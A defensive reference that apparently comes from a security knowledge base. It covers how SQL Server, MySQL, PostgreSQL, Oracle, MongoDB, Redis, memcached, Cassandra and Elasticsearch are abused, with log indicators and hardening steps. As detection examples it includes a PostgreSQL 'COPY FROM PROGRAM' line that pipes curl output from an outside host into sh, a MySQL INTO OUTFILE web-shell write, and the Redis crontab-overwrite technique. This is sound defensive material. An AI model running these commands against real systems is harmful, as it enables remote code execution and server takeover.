# Databases

reviewed: 2026-12-24

## microsoft-sql-server
ports: 1433, 1434
also: MSSQL, SQL Server, TDS, xp_cmdshell, sa account, linked server
attack: T1505.001, T1110, T1213.006, T1190
events: ref-windows-windows-event-logs-and-audit-policy, sysmon-1, evt-4688, evt-sql-18456
links: attack-sql-injection, attack-brute-force-and-password-guessing, attack-kerberoasting, artefact-database-backups-and-dumps
source: Microsoft, securing SQL Server | https://learn.microsoft.com/en-us/sql/relational-databases/security/securing-sql-server
source: Microsoft, xp_cmdshell | https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql
source: Microsoft, a failed sign-in | https://learn.microsoft.com/en-us/sql/relational-databases/errors-events/mssqlserver-18456-database-engine-error
source: Sigma, a change to xp_cmdshell | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/application/mssqlserver/win_mssql_xp_cmdshell_change.yml

SQL Server is Microsoft's database. Payroll, stock and booking systems all over the world keep their data in it.

It can also start Windows programs, through a command called xp_cmdshell. An administrator of the database can turn that on, so a guessed database password can become control of the server.

### Steps
who: app = Booking system | asks questions | app
who: db = SQL Server | listens on 1433 | db

app > db: "I am svc_booking"
Either with a Windows account, or with a name and password that only the database knows.
log: db | Application log, source MSSQLSERVER | on the database server
Event ID = 18453 ~ 18456 ! A failed sign-in. Hundreds an hour, mostly for a user called sa, are guesses.
Message = Login succeeded for user 'CORP\svc_booking' ~ Login failed for user 'sa'. Reason: Password did not match that for the login provided. [CLIENT: 198.51.100.21]
then: Successes are not written down unless you ask for them, in the server's properties, under Security.

app > db: "SELECT ... FROM bookings"
A question, written in SQL.
quiet: SQL Server does not log questions by itself. ~ Turn on SQL Server Audit for the tables that matter. Without it, nobody can say what was taken.

db > app: Rows of answers
Mostly small, and the same shape every time.
log: db | Zeek conn.log | on your network
id.resp_p = 1433
resp_bytes = 48213 ~ 9126805504 ! Nine gigabytes is not a booking. It is the whole table.

db > db: Nothing else should happen
A healthy database never starts other programs.
log: db | Sysmon log, event 1 | on the database server
ParentImage = C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe
Image = (nothing) ~ C:\Windows\System32\cmd.exe ! The database has opened a command prompt. This is xp_cmdshell, or something like it.

### Check
- Search the Application log for event 15457 with "xp_cmdshell" in it. It means that somebody changed the setting.
- List the members of sysadmin. Each one can take over the server.
- Look at linked servers, as they let one database run commands on the next.

### Normal
The same few application servers, using the same accounts, all day. Reports and backups run at night.

### Stop
- Leave xp_cmdshell off, and turn off the sa account.
- Run the service with an ordinary account that has no rights elsewhere, not as an administrator.
- Let only the application's servers reach port 1433, and close UDP 1434 if you do not need the browser service.

### Find
Is xp_cmdshell on? | SELECT value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell' | Any | query | 1 means on.
Who is an administrator | EXEC sp_helpsrvrolemember 'sysadmin' | Any | query | Includes Windows groups, so look inside those too.
Its log | C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Log\ERRORLOG | Windows | path | The number changes with the version.

## mysql-mariadb
ports: 3306
also: MySQL, MariaDB, mysqld, mysqldump
attack: T1213.006, T1110, T1190, T1505.003
events: ref-linux-journalctl-and-linux-logging, ref-network-telemetry-zeek
links: attack-sql-injection, attack-web-shell, artefact-database-backups-and-dumps, artefact-environment-files-and-application-configuration-secrets
source: MariaDB, the general query log | https://mariadb.com/docs/server/server-management/server-monitoring-logs/general-query-log
source: MariaDB, writing a file from a query | https://mariadb.com/docs/server/reference/sql-statements/data-manipulation/selecting-data/select-into-outfile
source: Zeek, the MySQL log | https://docs.zeek.org/en/master/scripts/base/protocols/mysql/main.zeek.html

MySQL, and its twin MariaDB, are the databases behind a great many websites. The website asks a question for nearly every page it shows.

The website's password for it sits in a settings file on the web server, so whoever breaks into one soon has the other. With enough rights, a question can even write a file, such as a web shell.

### Steps
who: web = Website | has the password | server
who: db = Database | listens on 3306 | db

web > db: "I am shopapp"
The server sends a random number, and the password is used to answer it.
log: db | Zeek mysql.log | on your network
id.orig_h = 10.0.8.3 ~ 198.51.100.21 ! A database that the internet can talk to.
cmd = login
arg = shopapp ~ root
success = T ~ F ! One is a typing mistake. A long run is guessing.

web > db: "SELECT name, price FROM products"
A website asks the same few dozen questions, with different numbers in them.
log: db | Zeek mysql.log | on your network
cmd = query
arg = SELECT name, price FROM products WHERE id = 7 ~ SELECT '<?php ...' INTO OUTFILE '/var/www/html/img/a.php' ! The database has been asked to write a program into the website's folder.

db > web: The rows
The count shows how much was handed over.
log: db | Zeek mysql.log | on your network
rows = 1 ~ 418220 ! Every customer, in one answer.
then: If the connection is encrypted, Zeek sees none of this. Use the database's own audit log.

### Check
- Look for INTO OUTFILE and LOAD_FILE in the questions. Websites do not need them.
- List every account, and where each may connect from. A percent sign means anywhere.
- Search for mysqldump running at an hour when no backup is planned.

### Normal
A constant stream from one or two web servers. One large read each night, for the backup.

### Stop
- Make it listen only on 127.0.0.1, or on the inside network.
- Give the website an account that can use its own tables and nothing more. Never FILE, and never root.
- Set secure_file_priv, so that questions cannot write wherever they like.

### Find
Settings | /etc/mysql/ | Linux | path | Look for bind-address.
The data | /var/lib/mysql/ | Linux | path | A copy of this folder is a copy of everything.
Accounts | SELECT user, host FROM mysql.user | Any | query | Read the host column closely.
Errors and failed sign-ins | /var/log/mysql/error.log | Linux | path | Newer versions may write to the journal.

## postgresql
ports: 5432
also: Postgres, psql, pg_hba.conf, COPY FROM PROGRAM
attack: T1213.006, T1110, T1059.004, T1190
events: ref-linux-journalctl-and-linux-logging, ref-network-telemetry-zeek
links: attack-sql-injection, attack-cryptojacking, artefact-database-backups-and-dumps
source: PostgreSQL, who may connect | https://www.postgresql.org/docs/current/auth-pg-hba-conf.html
source: PostgreSQL, COPY | https://www.postgresql.org/docs/current/sql-copy.html
source: PostgreSQL, logging | https://www.postgresql.org/docs/current/runtime-config-logging.html

PostgreSQL is a database for websites, maps, money and science. It is strict about data, and clear about who may connect.

A superuser can ask it to run a shell command, using COPY with the word PROGRAM. Robots look for open servers with an easy password, do exactly that, and set them to mining coins.

### Steps
who: app = Application | asks questions | app
who: db = PostgreSQL | listens on 5432 | db

app > db: "I am shopapp, for the database shop"
The server reads its list of rules from the top. The first one that fits decides.
log: db | PostgreSQL log | on the database server
message = connection authorized: user=shopapp database=shop ~ password authentication failed for user "postgres" ! The superuser's name, being guessed.
remote_host = 10.0.8.3 ~ 198.51.100.21
then: Connections are written down only if log_connections is on. Failures always are.

app > db: "SELECT ... FROM orders"
A question, and an answer.
log: db | PostgreSQL log | on the database server
message = statement: SELECT total FROM orders WHERE id = 8 ~ statement: COPY t FROM PROGRAM 'curl -s http://203.0.113.52/s | sh' ! A shell command, run by the database.
user_name = shopapp ~ postgres
then: Set log_statement to "ddl" at least. The default is to log none of them.

db > db: It works, and starts nothing else
Every program below it should be called postgres.
quiet: Look at the list of processes. There is nothing but postgres. ~ A shell or a curl with postgres as its parent. No ordinary database does that.

### Check
- Read pg_hba.conf from the top, and look for "trust" and for 0.0.0.0/0.
- List the superusers. One or two is enough.
- See whether the database server has been making its own connections to the internet.

### Normal
A fixed set of connections, held open by the application and used again and again. Cleaning jobs run by themselves.

### Stop
- Let it listen only where it is needed, and allow only your application servers.
- Ask for scram-sha-256 passwords on every line.
- Never let an application sign in as a superuser.

### Find
Who may connect | /etc/postgresql/<version>/<cluster>/pg_hba.conf | Linux | path | On other systems, ask the server: SHOW hba_file.
Settings | /etc/postgresql/<version>/<cluster>/postgresql.conf | Linux | path | Look for listen_addresses.
The data | /var/lib/postgresql/<version>/<cluster>/ | Linux | path | Only the postgres account should be able to read it.
Superusers | SELECT rolname FROM pg_roles WHERE rolsuper | Any | query | Run it once a month.

## oracle-net
ports: 1521
also: Oracle Database, TNS listener, SID, tnsnames.ora
attack: T1213.006, T1110, T1046, T1557
events: ref-network-telemetry-zeek
links: attack-brute-force-and-password-guessing, artefact-database-backups-and-dumps, service-microsoft-sql-server
source: Oracle, setting up the listener | https://docs.oracle.com/en/database/oracle/oracle-database/19/netag/configuring-and-administering-oracle-net-listener.html
source: Oracle, reading its log | https://docs.oracle.com/en/database/oracle/oracle-database/19/netag/troubleshooting-oracle-net-services.html
source: Oracle, the listener poisoning hole | https://www.oracle.com/security-alerts/alert-cve-2012-1675.html
source: Nmap, guessing the database's name | https://nmap.org/nsedoc/scripts/oracle-sid-brute.html

Oracle databases run banks, airlines and large shops. A program called the listener waits at the door, and passes each visitor to the right database.

You have to know the database's name before you can try a password, so attackers guess that first. On old versions, a stranger could tell the listener that they were the database.

### Steps
who: app = Application | knows the name | app
who: lsn = Listener | at the door | shield
who: db = Database | called SALES | db

app > lsn: "I want SALES"
The request also says which program is asking, and which user is running it.
log: lsn | listener.log | on the database server
CONNECT_DATA = (SERVICE_NAME=sales)(CID=(PROGRAM=webapp)(HOST=web01)(USER=webapp)) ~ (SID=TEST)(CID=(PROGRAM=)(HOST=)(USER=)) ! A guess at a name, from a tool that does not say who it is.
ADDRESS = (PROTOCOL=tcp)(HOST=10.0.8.3)(PORT=50112) ~ (PROTOCOL=tcp)(HOST=10.0.4.12)(PORT=50113)

lsn > app: "This way"
A number at the end of the line says how it went. Nought is good.
log: lsn | listener.log | on the database server
action = establish
result = 0 ~ 12505 ! No such name. Hundreds of these are somebody working through a list.

app > db: "I am app_user", and questions
From here on it is between the two of them.
quiet: The listener has done its job, and logs no more. ~ What was asked is recorded only if auditing is switched on inside the database.

### Check
- Count the results 12505 and 12514 for each address.
- Look for "service_register" lines for a database that is not on this server.
- Try the accounts that come with it, such as system and scott, with the passwords everybody knows.

### Normal
Many short connections from a few application servers, always asking for the same name.

### Stop
- Use valid node checking, so that the listener speaks only to servers you have named.
- Allow databases to register only from this server.
- Keep the port away from desks and from the internet.

### Find
The listener's settings | $ORACLE_HOME/network/admin/listener.ora | Any | path | The checks above go in sqlnet.ora, beside it.
Its state and log | lsnrctl status | Any | command | The line "Listener Log File" says where the log is.

## mongodb
ports: 27017
also: Mongo, NoSQL, mongod, NoSQL injection
attack: T1213.006, T1485, T1657, T1190
events: ref-linux-journalctl-and-linux-logging
links: attack-exposed-object-storage, attack-ransomware, service-elasticsearch, artefact-database-backups-and-dumps
source: MongoDB, security checklist | https://www.mongodb.com/docs/manual/administration/security-checklist/
source: MongoDB, who may do what | https://www.mongodb.com/docs/manual/core/authorization/
source: MongoDB, its log messages | https://www.mongodb.com/docs/manual/reference/log-messages/

MongoDB stores records as documents, much like the text a web page sends, in place of rows and columns.

It does not ask for a password unless you tell it to. Today it listens only to its own computer at first, but many have been opened to the world by hand, copied, wiped, and left with a ransom note.

### Steps
who: app = Application | on another server | app
who: db = MongoDB | listens on 27017 | db

app > db: Connect
The server writes a line of JSON for each new connection.
log: db | MongoDB log | on the database server
msg = Connection accepted
attr.remote = 10.0.8.3:50112 ~ 198.51.100.21:40122 ! The internet can reach your database.

app > db: "I am shopapp"
Only if access control is on. Otherwise this step does not happen.
log: db | MongoDB log | on the database server
c = ACCESS
msg = Successfully authenticated ~ (no such line) ! Somebody is reading data, and never had to say who they were.

app > db: "Find order 1043"
Quick questions are not logged. Slow ones are.
log: db | MongoDB log | on the database server
msg = Slow query ~ dropDatabase ! A database is being deleted. Look for a new one with a name like READ_ME.
attr.ns = shop.orders ~ shop.$cmd

### Check
- Connect from another computer without a password, and try to list the databases.
- List the databases, and read the names. A ransom note is stored as one of them.
- Compare the last good backup with today's size.

### Normal
Long connections from a few servers. Copies of the database also talk to each other all the time.

### Stop
- Turn on access control before you put any data in.
- Set bindIp to the inside address, and allow only your own servers through the firewall.
- Keep a backup that the database server itself cannot delete.

### Find
Settings | /etc/mongod.conf | Linux | path | Look for bindIp and security.authorization.
Its log | /var/log/mongodb/mongod.log | Linux | path | One JSON record for each line.
The data | /var/lib/mongodb/ | Linux | path | On Red Hat systems, /var/lib/mongo.
Its accounts | db.getSiblingDB("admin").system.users.find() | Any | query | Run it in mongosh.

## redis
ports: 6379
also: Valkey, cache, protected mode, redis-cli
attack: T1190, T1098.004, T1053.003, T1496.001
events: ref-linux-journalctl-and-linux-logging, ref-network-telemetry-zeek
links: attack-cryptojacking, attack-ssh-authorized-keys-persistence, attack-session-hijacking, service-memcached
source: Redis, security | https://redis.io/docs/latest/operate/oss_and_stack/management/security/
source: Redis, the settings file | https://github.com/redis/redis/blob/unstable/redis.conf
source: Redis, the record of refusals | https://redis.io/docs/latest/commands/acl-log/
source: Zeek, the Redis log | https://docs.zeek.org/en/master/scripts/base/protocols/redis/main.zeek.html

Redis keeps data in memory, so that websites can fetch it in an instant: sessions, shopping baskets, queues of work.

It was built for a trusted network. If a stranger can reach it with no password, they can tell it to save its data as a file anywhere it can write, and choose what the file says. That turns a cache into a way in.

### Steps
who: app = Website | needs a session | server
who: rd = Redis | listens on 6379 | db

app > rd: "GET session:7f3a"
Orders are short words, sent as plain text.
log: rd | Zeek redis.log | on your network
id.orig_h = 10.0.8.3 ~ 198.51.100.21 ! An outsider, and they were answered.
cmd.name = GET ~ CONFIG ! An order that changes the server itself.

rd > app: "r.lopez, basket of 3"
Whoever can read the sessions can use them.
quiet: Redis does not log ordinary orders. ~ It does not log these either. The numbers behind INFO commandstats show which orders have been used since it started, CONFIG and SAVE among them.

rd > rd: Save a copy to disk
It writes its memory to one file from time to time.
log: rd | Audit log, a watched file | on the server
name = /var/lib/redis/dump.rdb ~ /var/spool/cron/crontabs/root ! Redis has written a timetable of commands for root.
exe = /usr/bin/redis-server

### Check
- From another computer, send PING. If it says PONG without a password, so can anybody.
- Ask for CONFIG GET dir and CONFIG GET dbfilename, and see whether they still point at its own folder.
- Look for new keys in ~/.ssh and new cron jobs on the same server.

### Normal
Thousands of tiny orders a second, from your own application servers and nowhere else.

### Stop
- Leave protected mode on, and bind it to the inside address only.
- Set a password for each application with ACLs, and take CONFIG away from all of them.
- Never run it as root.

### Find
Settings | /etc/redis/redis.conf | Linux | path | Look for bind, protected-mode and requirepass.
The saved copy | /var/lib/redis/dump.rdb | Linux | path | Everything that was in memory.
Refusals | ACL LOG | Any | command | Wrong passwords and forbidden orders. Type it in redis-cli.

## memcached
ports: 11211
also: memcache, cache, UDP amplification, Memcrashed
attack: T1498.002, T1213, T1539
events: ref-network-telemetry-zeek
links: service-redis, attack-session-hijacking
source: memcached, its protocol | https://github.com/memcached/memcached/blob/master/doc/protocol.txt
source: memcached 1.5.6, UDP switched off | https://github.com/memcached/memcached/wiki/ReleaseNotes156
source: Cloudflare, attacks through memcached | https://blog.cloudflare.com/memcrashed-major-amplification-attacks-from-port-11211/

memcached remembers the results of slow work, so that a website does not have to do it twice. Everything in it is a copy, and is gone after a restart.

It has no password in its usual form. In 2018, attackers used open ones to send some of the largest floods seen until then, because a tiny question over UDP can bring back a huge answer.

### Steps
who: app = Website | asks first here | server
who: mc = memcached | listens on 11211 | db

app > mc: "get page:home"
If it has the answer, the website skips the database.
log: mc | Zeek conn.log | on your network
proto = tcp ~ udp ! New versions do not listen on UDP unless told to. Over UDP, the sender can be faked.
id.orig_h = 10.0.8.3 ~ 192.0.2.200 ! Probably not the sender. It is more likely to be the victim.

mc > app: "Here it is"
Usually a few kilobytes.
log: mc | Zeek conn.log | on your network
orig_bytes = 912 ~ 15
resp_bytes = 48213 ~ 750000 ! Fifteen bytes in, three quarters of a million out, aimed at somebody else.

app > mc: "set page:home for 60 seconds"
Anybody who can connect may write as well as read.
quiet: There is no log of what was stored. ~ Nor of who changed it. If pages show something that nobody wrote, look here.

### Check
- Send "stats" from a desk, and from outside. Nobody but your web servers should get an answer.
- Compare bytes in with bytes out on this port at the edge of your network.
- Find out whether sessions are kept in it, as anybody who reads them can use them.

### Normal
Very busy, between a few servers that sit side by side. Nothing crosses the edge of the network.

### Stop
- Listen on 127.0.0.1 or the inside address, and close UDP with -U 0.
- Block port 11211 in both directions at the edge.

### Find
Settings | /etc/memcached.conf | Linux | path | -l is the address it listens on. On Red Hat systems, /etc/sysconfig/memcached.
What is in use | echo stats \| nc -q1 127.0.0.1 11211 | Linux | command | Shows how long it has run, and how many items it holds.

## apache-cassandra
ports: 9042
also: CQL, cqlsh, wide-column database, JMX 7199
attack: T1213.006, T1110, T1078.001
events: ref-linux-journalctl-and-linux-logging
links: service-mongodb, artefact-database-backups-and-dumps
source: Apache Cassandra, security | https://cassandra.apache.org/doc/latest/cassandra/managing/operating/security.html
source: Apache Cassandra, audit logging | https://cassandra.apache.org/doc/latest/cassandra/managing/operating/audit_logging.html
source: Apache Cassandra, its settings file | https://github.com/apache/cassandra/blob/trunk/conf/cassandra.yaml

Cassandra spreads one database over many servers, so that it keeps working when some of them fail. It is used for messages, events and readings that never stop coming.

As it is installed, it lets everybody in and allows everything. When the password check is turned on, it starts with a user called cassandra, whose password is cassandra.

### Steps
who: app = Application | stores readings | app
who: c1 = One server | takes the question | db
who: c2 = The others | hold copies | db

app > c1: "I am sensors_app"
Any server in the group can take the question.
log: c1 | Audit log | on the database server
type = LOGIN_SUCCESS ~ LOGIN_ERROR ! Somebody is guessing. Check the source address next.
user = sensors_app ~ cassandra ! The built-in superuser. It should have been switched off on the first day.
source = 10.0.8.3 ~ 10.0.4.12

c1 > c2: "Do you have this one?"
It asks enough of them to be sure of the answer.
quiet: Servers talk to each other on port 7000, in the clear unless you encrypt it. ~ Anybody who can join the group is sent a share of the data. Watch for one that nobody set up.

c1 > app: The rows
The audit log, once it is on, keeps the question.
log: c1 | Audit log | on the database server
type = SELECT ~ DROP_KEYSPACE ! A whole set of tables was thrown away.
ks = readings
operation = SELECT * FROM readings.today WHERE sensor = 12

### Check
- Sign in as cassandra with the password cassandra. It should fail.
- Look at the list of servers, and find an owner for each one.
- See whether port 7199 answers from another machine. It controls the server, and is not meant to be shared.

### Normal
A steady flow of small writes, spread evenly. The servers copy data between themselves around the clock.

### Stop
- Turn on the password check and the rights check. Both are off at first.
- Make a new superuser, then switch off the built-in one.
- Encrypt the traffic between servers, and keep it on a network of its own.

### Find
Settings | /etc/cassandra/cassandra.yaml | Linux | path | AllowAllAuthenticator means that nobody is asked who they are.
The servers in the group | nodetool status | Linux | command | UN means up and normal.
Is the audit log on? | audit_logging_options in cassandra.yaml | Linux | path | It is off until you turn it on.

## elasticsearch
ports: 9200, 9300
also: Elastic, ELK, OpenSearch, Kibana, search engine
attack: T1213.006, T1190, T1485
events: ref-linux-journalctl-and-linux-logging
links: service-mongodb, service-syslog, attack-log-clearing-and-defence-impairment
source: Elastic, security | https://www.elastic.co/docs/deploy-manage/security
source: Elastic, security that sets itself up | https://www.elastic.co/docs/deploy-manage/security/self-auto-setup
source: Elastic, audit events | https://www.elastic.co/docs/reference/elasticsearch/elasticsearch-audit-events
source: Elastic, network settings | https://www.elastic.co/docs/reference/elasticsearch/configuration-reference/networking-settings

Elasticsearch searches huge piles of text in an instant. Many companies keep their logs in it, and many websites use it for their search box.

It speaks HTTP, so any browser can ask it questions. Versions before 8 did not ask for a password unless you set one up, and open ones have leaked billions of records.

### Steps
who: you = Kibana | shows the results | app
who: es = Elasticsearch | listens on 9200 | db

you > es: "I am kibana_system"
Since version 8 it makes its own passwords and certificates when it first starts.
log: es | Elasticsearch audit log | on the server
event.action = authentication_success ~ anonymous_access_denied ! Somebody asked without giving a name. If there is no such line, and still an answer, the door is open.
user.name = kibana_system
origin.address = 10.0.8.5:50112 ~ 198.51.100.21:40122

you > es: "Search the web logs for 404"
The question is a small piece of JSON, sent to a web address.
log: es | Elasticsearch audit log | on the server
url.path = /logs-web/_search ~ /_all/_search ! Every index at once, in place of one.
request.method = POST

es > you: The matches
Ten at a time, unless you ask for more.
quiet: The audit log does not say how much was sent. ~ Look at the network. Pages of ten thousand, one after another, are somebody taking a copy.

### Check
- Open port 9200 from a desk with no password. You should be told no.
- List the indexes. One called read_me, or a set that has vanished, is a wiped server.
- If it holds your logs, find out who may delete them.

### Normal
New logs arriving every second, and people searching in working hours. Its own servers talk to each other on port 9300.

### Stop
- Keep security switched on, and never turn it off to make an error go away.
- Let only Kibana and the log shippers reach 9200, and only its own servers reach 9300.
- Give log shippers an account that may add and never delete.

### Find
Settings | /etc/elasticsearch/elasticsearch.yml | Linux | path | Look for xpack.security.enabled and network.host.
Its logs | /var/log/elasticsearch/ | Linux | path | The audit log ends in _audit.json, and is off at first.
The data | /var/lib/elasticsearch/ | Linux | path | Names in here are codes, not words.
Its indexes | GET /_cat/indices?v | Any | query | Shows each one, with its size.
